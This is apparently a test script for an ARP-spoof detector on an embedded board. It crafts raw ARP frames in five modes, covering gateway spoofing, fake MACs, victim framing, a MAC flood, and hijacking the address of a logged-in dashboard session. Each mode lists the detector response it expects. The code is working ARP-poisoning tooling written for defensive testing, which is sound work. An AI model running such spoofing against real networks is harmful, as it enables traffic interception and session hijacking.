#!/usr/bin/env python3
"""ARP spoofing of the gateway, aimed at the board only (S3.2).

Runs on a Linux PC on the board's LAN. Every frame goes to the board's MAC
(unicast), so no other device's ARP cache is touched. The Ethernet source is
always this PC's own MAC (Wi-Fi drops anything else); the *ARP* sender MAC,
which is what poisons a cache and what the board checks, varies by mode.

    sudo python3 test/lan/arpspoof.py --board <board ip> --gw <gateway ip> --iface <lan iface> MODE

MODE:
  self     this PC claims the gateway for --secs, with an ordinary ARP request
           from its own IP every 5 s. Expect: one high "arp_spoof" event with this
           PC's MAC; its IP confirmed; ~30 s after the spoof stops, a
           scan-back of this PC (computer / linux).
  fake     a made-up MAC claims the gateway, nothing else. Expect: one event
           with that MAC, src null, ident state no_ip; nothing scanned.
  frame    a made-up MAC claims the gateway AND the IP given by --victim.
           Expect: the victim's IP is not confirmed (its real owner answers
           too, or only the owner answers); never scanned; src stays null.
  flood    20 made-up MACs claim the gateway. Expect: 4 events (4 new MACs a
           minute); the rest counted in the log as not reported.
  session  a made-up MAC claims --victim (the device logged in to the
           dashboard) to the board, 3 times; the gateway is left alone.
           The first step of a man in the middle on the owner's session.
           Expect: at once "session address claimed by another MAC" in the
           board's log, the session ends, the QR is redrawn with a new
           token; the victim's dashboard falls back to the login page.

Needs root (raw socket). The board pins the gateway's MAC, so even its own
traffic keeps going to the real gateway. Use the UI's Clear button (or
POST /api/clear) between runs; it also makes the board learn the gateway again.
"""
import argparse
import fcntl
import os
import socket
import struct
import subprocess
import time

ETH_P_ARP = 0x0806


def iface_mac(iface):
    with open(f"/sys/class/net/{iface}/address") as f:
        return bytes.fromhex(f.read().strip().replace(":", ""))


def iface_ip(iface):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    packed = fcntl.ioctl(s.fileno(), 0x8915, struct.pack("256s", iface.encode()[:15]))  # SIOCGIFADDR
    return socket.inet_aton(socket.inet_ntoa(packed[20:24]))


def board_mac(board, iface):
    """The board's MAC from this PC's ARP cache (pinged first, on the LAN interface)."""
    subprocess.run(["ping", "-c", "1", "-W", "1", "-I", iface, board], stdout=subprocess.DEVNULL, check=False)
    with open("/proc/net/arp") as f:
        for line in f.read().splitlines()[1:]:
            p = line.split()
            if p[0] == board and p[5] == iface and p[3] != "00:00:00:00:00:00":
                return bytes.fromhex(p[3].replace(":", ""))
    raise SystemExit(f"no ARP entry for {board} on {iface}")


def fake_mac():
    m = bytearray(os.urandom(6))
    m[0] = (m[0] & 0xFC) | 0x02          # locally administered, unicast
    return bytes(m)


def arp(op, eth_src, eth_dst, sender_mac, sender_ip, target_mac, target_ip):
    eth = eth_dst + eth_src + struct.pack("!H", ETH_P_ARP)
    body = struct.pack("!HHBBH", 1, 0x0800, 6, 4, op) + sender_mac + sender_ip + target_mac + target_ip
    return eth + body


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--board", required=True)
    ap.add_argument("--gw", required=True)
    ap.add_argument("--iface", required=True)
    ap.add_argument("--victim", help="frame / session: an IP whose real owner is on the LAN")
    ap.add_argument("--secs", type=int, default=15)
    ap.add_argument("mode", choices=["self", "fake", "frame", "flood", "session"])
    a = ap.parse_args()

    me_mac, me_ip = iface_mac(a.iface), iface_ip(a.iface)
    bmac, bip, gw = board_mac(a.board, a.iface), socket.inet_aton(a.board), socket.inet_aton(a.gw)
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(ETH_P_ARP))
    s.bind((a.iface, 0))

    def spoof(sender_mac, n):
        for _ in range(n):
            s.send(arp(2, me_mac, bmac, sender_mac, gw, bmac, bip))      # "gateway is at sender_mac"
            time.sleep(1)

    if a.mode == "self":
        # Spoof first, then ordinary ARP from this PC's own IP (as bettercap's probes do):
        # the board only looks at a spoofer's other ARP once it knows the MAC.
        print(f"claiming {a.gw} as this PC for {a.secs} s")
        for i in range(a.secs):
            s.send(arp(2, me_mac, bmac, me_mac, gw, bmac, bip))
            if i % 5 == 1:
                s.send(arp(1, me_mac, bmac, me_mac, me_ip, b"\0" * 6, bip))   # who has board, tell me
            time.sleep(1)
    elif a.mode == "fake":
        m = fake_mac()
        print(f"claiming {a.gw} as {m.hex(':')} for {a.secs} s")
        spoof(m, a.secs)
    elif a.mode == "frame":
        if not a.victim:
            raise SystemExit("frame needs --victim <ip of another device>")
        m, victim = fake_mac(), socket.inet_aton(a.victim)
        print(f"{m.hex(':')} claims {a.gw} and {a.victim} for {a.secs} s")
        for _ in range(a.secs):
            s.send(arp(2, me_mac, bmac, m, gw, bmac, bip))
            s.send(arp(1, me_mac, bmac, m, victim, b"\0" * 6, bip))     # as if the victim asked
            time.sleep(1)
    elif a.mode == "session":
        if not a.victim:
            raise SystemExit("session needs --victim <ip of the device logged in to the dashboard>")
        m, victim = fake_mac(), socket.inet_aton(a.victim)
        print(f"{m.hex(':')} claims {a.victim} to the board, 3 times")
        for _ in range(3):
            s.send(arp(2, me_mac, bmac, m, victim, bmac, bip))          # "victim is at m"
            time.sleep(1)
    else:
        for i in range(20):
            s.send(arp(2, me_mac, bmac, fake_mac(), gw, bmac, bip))
            time.sleep(0.1)
        print("20 MACs claimed the gateway")
    print("done; watch the board's log and the UI (the scan-back starts ~30 s after the spoof stops)")


if __name__ == "__main__":
    main()
